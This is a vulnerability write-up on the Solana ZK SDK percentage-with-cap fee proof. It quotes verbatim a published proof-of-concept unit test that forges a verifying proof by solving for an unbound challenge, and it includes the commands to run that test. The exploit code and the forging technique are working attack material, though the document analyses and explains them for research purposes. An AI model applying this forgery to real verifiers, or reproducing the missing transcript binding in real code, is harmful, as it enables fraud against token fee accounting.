Solana ZK ElGamal, part two — the public PoC, the closed form it solves, and the one command that runs it

Unlike episode 2, this one has a published proof of concept, and it is a unit test. That makes the entry
unusually checkable: the claim "a forged fee proof verifies" is not a narrative, it is `#[test] fn test_fake_proof`
passing on a tree that lacks one line.

Source: `github.com/randomsleep/agave`, commit `04a9559880b216311067833b45ed3d8bdc132ae5`, message "add poc",
touching two files: `zk-sdk/src/encryption/pedersen.rs` (+3/−1) and
`zk-sdk/src/sigma_proofs/percentage_with_cap.rs` (+76/−52, including the new test). Reproduced verbatim in §2-§3,
with the verifier's side of the algebra in §4. Nothing here is reconstructed — this is the finder's code as
published, and the comments in it are his.

================================================================================
§1  What the PoC has to defeat, in one sentence
================================================================================

`verify` requires one multiscalar sum to be the identity (src.md §1). Every coefficient in that sum is public
except the ones involving `c_max_proof`, and `c_max_proof` enters **linearly**. So the verification equation is
affine in the one variable the prover controls:

    A · c_max_proof + B = 0        →        c_max_proof = −A⁻¹ · B

where `A` and `B` are group elements computable from the commitments, the `Y`s and the challenges. `A` is a scalar
multiple of nothing interesting — it is a group element the attacker can invert *as an input to a scalar
multiplication*, which is not a discrete log. That is the whole trick, and it is why the PoC's forging step is one
arithmetic expression rather than a search.

================================================================================
§2  The two changes, verbatim
================================================================================

**(a) Make Pedersen openings zero, so the commitments are deterministic.** In
`zk-sdk/src/encryption/pedersen.rs`:

        pub fn new<T: Into<Scalar>>(amount: T) -> (PedersenCommitment, PedersenOpening) {
    -       let opening = PedersenOpening::new_rand();
    +       // let opening = PedersenOpening::new_rand();
    +       // Without losing generality and to make it easier to forge proof, we set the randomizer to zero.
    +       let opening = PedersenOpening(Scalar::ZERO);
            let commitment = Pedersen::with(amount, &opening);

            (commitment, opening)
        }

This is a test convenience, not part of the vulnerability: with a zero opening, `C = amount·G` for every
commitment, so the attacker knows the exact group elements it is cancelling and does not have to model random
blinding factors. The verifier never sees the opening; a real attacker would keep the honest `Pedersen::new`.

**(b) Forge the simulated branch.** In `PercentageWithCapProof::create_proof_percentage_below_max`, the honest
version picks `z_max_proof`, `c_max_proof` at random and solves for `Y_max_proof` (src.md §2). The PoC pins values
instead:

        // simulate max proof
        let m = Scalar::from(max_value);
        let _C_percentage = percentage_commitment.get_point();

        // let z_max_proof = Scalar::random(&mut OsRng);
        let z_max_proof = Scalar::ONE;
        // let c_max_proof = Scalar::random(&mut OsRng); // random challenge

        // solve for Y_max in the verification algebraic relation
        // let Y_max_proof = RistrettoPoint::multiscalar_mul(
        //     vec![z_max_proof, -c_max_proof, c_max_proof * m],
        //     vec![&(*H), C_percentage, &(*G)],
        // )
        // .compress();
        let Y_max_proof = H.compress();

        ...

        let y_x = Scalar::ZERO; // Scalar::random(&mut OsRng);
        let y_delta = Scalar::ONE;
        let y_claimed = Scalar::ONE;

        let Y_delta = // 1 * H
            RistrettoPoint::multiscalar_mul(vec![y_x, y_delta], vec![&G, &(*H)]).compress();
        assert_eq!(Y_delta.decompress().unwrap(), *H);
        let Y_claimed = // 1 * H
            RistrettoPoint::multiscalar_mul(vec![y_x, y_claimed], vec![&G, &(*H)]).compress();
        assert_eq!(Y_claimed.decompress().unwrap(), *H);

        transcript.append_point(b"Y_max_proof", &Y_max_proof);
        transcript.append_point(b"Y_delta", &Y_delta);
        transcript.append_point(b"Y_claimed", &Y_claimed);

        let c = transcript.challenge_scalar(b"c");

        let z_x = Scalar::ZERO; // c_equality * x + y_x;
        let z_delta = Scalar::ONE; // c_equality * r_delta + y_delta;
        let z_claimed = Scalar::ONE; // c_equality * r_claimed + y_claimed;

        transcript.append_scalar(b"z_max", &z_max_proof);
        transcript.append_scalar(b"z_x", &z_x);
        transcript.append_scalar(b"z_delta_real", &z_delta);
        transcript.append_scalar(b"z_claimed", &z_claimed);

        let w = transcript.challenge_scalar(b"w");
        let ww = w * w;

        let percentage_amount = 1u64;
        let claimed_amount = delta_amount - 10; // Use a different claimed amount here!
        // Forge the proof by choosing a value for c_max_proof to satisfy the verification equation
        // This is dobale because changing `c_max_proof` does not change the `w` value. (i.e., `c_max_proof` is not absorbed into the transcript)
        let c_max_proof = - (w * (z_x - c * Scalar::from(delta_amount)) + ww * (z_x - c * Scalar::from(claimed_amount)))
            * (Scalar::from(percentage_amount) - m + w * Scalar::from(delta_amount) + ww * Scalar::from(claimed_amount)).invert();

        let percentage_max_proof = PercentageMaxProof {
            Y_max_proof,
            z_max_proof,
            c_max_proof,
        };

Read what the prover chose, in order: `Y_max_proof = H` (a constant, no relation to anything); `Y_delta =
Y_claimed = H`; then it read `c` and `w` off the transcript; then it solved for `c_max_proof`. The four `z` values
were *asserted* to be `1, 0, 1, 1` with no algebraic justification — they are not answers to anything.

And the comment `Use a different claimed amount here!` with `delta_amount - 10` is the money shot: the
`claimed_commitment` in the test opens to `delta − 10`, while the verifier's equation is asked to certify the fee
relationship for `delta`. It passes.

================================================================================
§3  The test that runs it, verbatim
================================================================================

        #[test]
        fn test_fake_proof() {
            let transfer_amount: u64 = 1;
            let max_value: u64 = 3;

            let percentage_rate: u16 = 400; // 4%
            let percentage_amount: u64 = 1;
            let delta: u64 = 9600; // 1*10000 - 1*400

            let (transfer_commitment, transfer_opening) = Pedersen::new(transfer_amount);
            let (percentage_commitment, percentage_opening) = Pedersen::new(percentage_amount);

            let scalar_rate = Scalar::from(percentage_rate);
            let delta_commitment =
                &percentage_commitment * &Scalar::from(10000_u64) - &transfer_commitment * &scalar_rate;
            let delta_opening =
                &percentage_opening * &Scalar::from(10000_u64) - &transfer_opening * &scalar_rate;
            assert_eq!(*delta_opening.get_scalar(), Scalar::ZERO);

            // Use a different claimed amount here!
            let (claimed_commitment, claimed_opening) = Pedersen::new(delta - 10);

            let mut prover_transcript = Transcript::new(b"test");
            let mut verifier_transcript = Transcript::new(b"test");

            let proof = PercentageWithCapProof::new(
                &percentage_commitment,
                &percentage_opening,
                percentage_amount,
                &delta_commitment,
                &delta_opening,
                delta,
                &claimed_commitment,
                &claimed_opening,
                max_value,
                &mut prover_transcript,
            );

            proof
                .verify(
                    &percentage_commitment,
                    &delta_commitment,
                    &claimed_commitment,
                    max_value,
                    &mut verifier_transcript,
                )
                .unwrap();
        }

The failure of the honest world is in one line: `claimed_commitment` commits to `delta − 10`, `delta` is what the
proof is about, and `verify(...).unwrap()` succeeds. Delete the appended `c_max_proof` from the fixed verifier and
this test fails; put it back and it passes.

**How to run it** (the write-up pins `solana-zk-sdk` 3.0.0; the crate was later extracted — see src.md §6):

    git clone https://github.com/randomsleep/agave && cd agave
    git checkout 04a9559880b216311067833b45ed3d8bdc132ae5
    cargo test -p solana-zk-sdk --lib -- \
        sigma_proofs::percentage_with_cap::test::test_fake_proof --exact --show-output

We did not run it in this workspace (the checkout would be a multi-gigabyte Rust build for a test whose result is
not in doubt against a tree we can read), and no output is quoted as if we had.

================================================================================
§4  Why the closed form is what it is
================================================================================

The coefficient list in src.md §1 makes the dependence explicit. Group the sum by the terms containing
`c_max_proof` (recall `c_equality = c − c_max_proof`, so `c_equality` is affine in `c_max_proof` too):

    terms with c_max_proof:   c_max_proof·C_max − c_max·m·G
                            + w·(c_max_proof)·C_delta      (from −w·c_equality·C_delta)
                            + ww·(c_max_proof)·C_claimed    (from −ww·c_equality·C_claimed)

    terms independent:        −z_max·H + Y_max + w·z_x·G + w·z_delta·H − w·c·C_delta − w·Y_delta
                            + ww·z_x·G + ww·z_claimed·H − ww·c·C_claimed − ww·Y_claimed

`c_max_proof = −A⁻¹B` is the PoC's expression with `A` and `B` expanded — which is why the published line has the
shape "numerator linear in `w`, `ww`, `c`, divided by a scalar linear in `w`, `ww`". The `.invert()` at the end is
the only operation that could fail, and it fails only if the denominator is zero, a probability around `2⁻²⁵²`
for a random `w`.

That is also the exact sense in which the missing append is fatal: with `w` fixed before `c_max_proof`, `A` and `B`
are known constants and the equation has one solution that can be written down. With `w = H(…, c_max_proof)`, the
same equation becomes `A(c_max_proof)·c_max_proof + B(c_max_proof) = 0` where both sides depend on the hash
output — a fixed-point problem.

================================================================================
§5  What this PoC does not show
================================================================================

It does not show a token transfer, a minted balance, or a fee authority being paid. It is a unit test of a
verifier, and it establishes exactly one thing: that a `PercentageWithCapProof` about a commitment to `delta − 10`
is accepted as a proof about `delta`. Everything downstream — which Token-2022 instruction consumes that proof,
what the fee accounting does with a fee that does not match the amount, whether the surrounding range proofs
constrain the result — is a separate analysis that the write-up does in prose (fee can be set to zero, or made
arbitrarily large and burned/minted depending on parameters) and that this folder does not claim to have
reproduced end-to-end.

The reason that distinction is worth keeping: a reader who sees `unwrap()` and walks away thinking "infinite
money" has skipped the part where the forged fee still has to survive the rest of the transfer. A reader who sees
it and thinks "the fee constraint is gone" has it exactly right.
